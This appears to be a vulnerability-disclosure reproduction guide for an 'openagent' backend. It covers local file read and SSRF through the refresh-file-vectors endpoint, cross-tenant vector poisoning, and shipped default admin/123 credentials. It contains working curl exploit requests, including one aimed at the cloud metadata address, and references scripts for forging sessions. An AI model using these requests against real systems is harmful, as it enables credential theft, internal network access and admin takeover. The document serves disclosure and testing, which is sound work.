# REPRODUCE.md — openagent findings

Target: `the-open-agent/openagent` @ `4537a5a791fb25cb33197786bb0ab71d8dda275d`
Backend listens on port **14000** (`conf/app.conf` → `httpport`). Run only against instances you own or are authorised to test.

## Prerequisites

- Go toolchain (for the object-layer test) or a running openagent instance
- For OA-RAG-01 live repro: a signed-in **store-admin** session (Casdoor user type `chat-admin`, or user tag `教师`/`家长`), and a store with a configured embedding + model provider
- For OA-AUTH-01 live repro: a fresh instance with local password sign-in enabled (no Casdoor issuer configured — the default)
- Real-Casdoor script: docker, Go, python3, curl, jq; localhost only (plus a Docker bridge network for the isolated SSRF target)

## Real Casdoor store-admin E2E (verified 2026-12-22)

```bash
./pocs/casdoor_reproduce.sh
```

This is the authoritative reproduction for OA-RAG-01. It starts a local Casdoor
instance (`127.0.0.1:18000`), creates two independent store-admins:
`built-in/teacher1` (attacker) and `built-in/victim1` (second tenant), starts
openagent with a real Casdoor issuer, and signs in through real OAuth code flow.
It then proves:

- `teacher1` is denied on global-only `GET /api/get-global-sites` (not a global admin)
- pre-existing controlled-deployment config (`controlled-deployment/app.conf`) marker
  is read outside the storage root and returned via `GET /api/get-global-vectors`
- SSRF reaches a **separate isolated Docker container** on its own bridge network
  (`172.30.0.10:19002`, network `oa-ssrf-net`) and its response body is returned
- `victim1` creates own store `tenant-victim-store`, reads own vector,
  `teacher1` refreshes the victim's file in that store, and `victim1` then
  retrieves the poisoned text; on audited master the victim's original vector
  is deleted and replaced (`ORIGINAL_DELETED: True`)

Requires docker, Go, python3, curl, jq; localhost only. Artifacts land in
`/tmp/opencode/oa-casdoor-repro` (override with `WORK=`). Captures:
`evidence/captures/casdoor-real/`.

Environment variables:

- `OA_BIN=/path/to/openagent` — use a pre-built binary instead of building from `OA_SRC`
- `MOCK_PORT` (default 19001), `SSRF_PORT` (default 19002), `SSRF_IP` (default 172.30.0.10) — all configurable
- `EXPECT_DELETE=0` — for release builds where owner-scoped `DeleteVectorsByFile` skips admin-owned vectors, so cross-tenant poisoning is verified without requiring deletion (see version notes below)

### Release-binary reproduction (verified 2026-12-22)

Official Linux x86_64 release assets were downloaded and checked against the
publisher's release checksum files (see `evidence/captures/release/release_provenance.txt`,
`publisher_checksums_v*.txt`, and `release_binaries_sha256.txt`). Re-download and
verify them with:

```bash
./pocs/verify_release_binaries.sh /tmp/oa-release-bin
```

v2.94.3, v2.94.4 and v2.95.1 all passed the full real-Casdoor script with
`EXPECT_DELETE=0` (`ALL REAL-CASDOOR CHECKS PASSED`); local file read, isolated
SSRF, and cross-tenant poisoning were reproduced on all three. On those release
tags `DeleteVectorsByFile` filters by `store.Owner` while vectors are stored with
`owner=admin`, so `ORIGINAL_DELETED: False` (original vector remains; poison
insertion still succeeds). On audited master `4537a5a`, `DeleteVectorsByFile` no
longer filters by owner, so the original vector is deleted (`ORIGINAL_DELETED: True`).

```bash
# Example: v2.95.1 release binary
OA_BIN=/tmp/oa-release-bin/openagent_2.95.1 WORK=/tmp/oa-rel-2.95.1 EXPECT_DELETE=0 ./pocs/casdoor_reproduce.sh
```

## Local-signin E2E harness (verified 2026-12-22)

```bash
./pocs/e2e_reproduce.sh [path-to-openagent-checkout]   # default ~/Repos/openagent
```

Builds the backend, starts a fresh SQLite instance on :14000 plus a mock
embeddings/SSRF endpoint on an auto-selected free port, then runs 8 stages / 15
assertions: `admin`/`123` remote signin → unauthenticated negative control →
providers → local-file read and SSRF exfiltrated through `/api/get-global-vectors`
→ vector delete+insert integrity check → forged **store-admin** session
(`chat-admin`, `IsAdmin=false`; denied on global-only endpoints) exploits the bug
→ forged **regular-user** session is denied. Session forging
(`pocs/forge_storeadmin_session.go`) is a lab harness only; use
`pocs/casdoor_reproduce.sh` for the real Casdoor path. Verified 2026-12-22:
`ALL 15 CHECKS PASSED`.

## OA-RAG-01 — manual HTTP steps

```bash
# 1. Sign in (store-admin, or admin for the mechanics proof) and save cookies:
curl -c cookies.txt -X POST http://127.0.0.1:14000/api/signin \
  -H 'Content-Type: application/json' \
  -d '{"username":"<store-admin>","password":"<password>"}'

# 2. Point the "file URL" at a local path. file.Url is trusted verbatim.
curl -b cookies.txt -X POST http://127.0.0.1:14000/api/refresh-file-vectors \
  -H 'Content-Type: application/json' \
  -d '{"owner":"admin","store":"store-built-in","name":"probe.md","url":"conf/app.conf"}'
# Expected: {"status":"ok","msg":"","data":true,...}

# 3. Read the exfiltrated text:
curl -b cookies.txt http://127.0.0.1:14000/api/get-global-vectors
```

SSRF variant: set `url` to an internal address such as `http://169.254.169.254/...`
or an isolated internal service. Response text lands in the vector row.

Object-layer proof (no HTTP server needed):

```bash
cd /path/to/openagent   # at commit 4537a5a
cp pocs/refresh_file_vectors_test.go object/refresh_file_vectors_poc_test.go

# Three stale upstream test files break compilation at this commit; replace each
# with a one-line stub via a Go build overlay:
printf 'package object\n' > /tmp/empty_pkg_test.go
cat > /tmp/oa-overlay.json <<'JSON'
{"Replace":{
  "/path/to/openagent/object/org_test.go":"/tmp/empty_pkg_test.go",
  "/path/to/openagent/object/name_test.go":"/tmp/empty_pkg_test.go",
  "/path/to/openagent/object/video_import_test.go":"/tmp/empty_pkg_test.go"
}}
JSON

go test -vet=off -overlay=/tmp/oa-overlay.json ./object \
  -run TestRefreshFileVectorsLocalFileRead -v
rm object/refresh_file_vectors_poc_test.go
```

Expected output includes `LOCAL_FILE_SECRET_12345` and `--- PASS`.

## Affected version ranges (boundary evidence)

Evidence file: `evidence/captures/release/version_boundary_source.txt`.

- **OA-RAG-01:** v1.742.0 through v2.95.1 and master (`4537a5a`).
  - `/api/refresh-file-vectors` first appears in v1.742.0; v1.741.0 has no such route.
  - `chat-admin` has been counted as admin by `util.IsAdmin` since v1.732.3, so store-admins could reach the endpoint from v1.742.0.
  - v2.94.4 introduced a separate store-admin Casbin role with a deny list that omitted `/api/refresh-file-vectors`, `/api/get-global-vectors`, and `/api/get-vectors`.
  - Official release binaries verified vulnerable: v2.94.3, v2.94.4, v2.95.1. v1.x tags have no official binaries and were verified from source tags.
  - Cross-tenant deletion occurs on master `4537a5a` (owner-agnostic `DeleteVectorsByFile`); release tags v2.94.x/v2.95.1 keep the original vector but still accept the attacker's poisoned vector.
- **OA-AUTH-01:** v1.778.0 through v2.95.1 and master (`4537a5a`).
  - `InitUsers` creating `admin`/`123` first appears in v1.778.0 (2026-04-29); v1.777.3 has no `InitUsers`.
  - Official release binaries v2.94.3, v2.94.4, v2.95.1 verified: fresh install accepts `admin`/`123`; bcrypt hash unchanged after restart; v2.94.4 → v2.95.1 upgrade on the same DB keeps the same hash and sign-in works.

## OA-AUTH-01 — default admin credentials

Deployment assumptions: the shipped `conf/app.conf` has `issuer =` empty and
`runmode = dev`, so `IsSigninEnabled()` is true and `InitUsers()` creates
`admin`/`123` on a fresh instance (capture: `evidence/captures/oa-default-signin-config.txt`).
If a Casdoor `issuer` is configured, `InitUsers()` returns early and the finding
does not apply. The backend port must be reachable, and the default password
must not have been replaced before exposure.

```bash
# Fresh instance, local signin enabled (default, no Casdoor issuer):
curl -X POST http://127.0.0.1:14000/api/signin \
  -H 'Content-Type: application/json' \
  -d '{"username":"admin","password":"123"}'
# Expected: success response with session claims — admin created by InitUsers()
# with password "123".
```

Release-binary check including restart and upgrade (verified 2026-12-22):

```bash
./pocs/verify_release_binaries.sh /tmp/oa-release-bin
./pocs/release_auth_verify.sh /tmp/oa-release-bin/openagent_2.94.4 /tmp/oa-auth-2.94.4
# Optional upgrade check on the same SQLite DB:
UPGRADE_BIN=/tmp/oa-release-bin/openagent_2.95.1 ./pocs/release_auth_verify.sh /tmp/oa-release-bin/openagent_2.94.4 /tmp/oa-auth-2.94.4
```

Expected output: `FRESH_SIGNIN_OK`, `RESTART_SIGNIN_OK ... same=yes`, and
`UPGRADE_SIGNIN_OK ... same=yes`. Captures: `evidence/captures/release/auth_default_admin_v2.94.3.txt`,
`auth_default_admin_v2.94.4.txt`, `auth_default_admin_v2.95.1.txt`.

## OA-AUTH-02 — hardening note only

`signinWithPassword` has no rate limiting, lockout, captcha, or login audit.
This was **dropped as an independent CVE candidate** in review; it is kept only
as supporting hardening context. `pocs/signin_default_admin.sh` also shows the
absence of 429/lockout on repeated bad attempts. Evidence:
`evidence/captures/oa-no-ratelimit-grep.txt`.
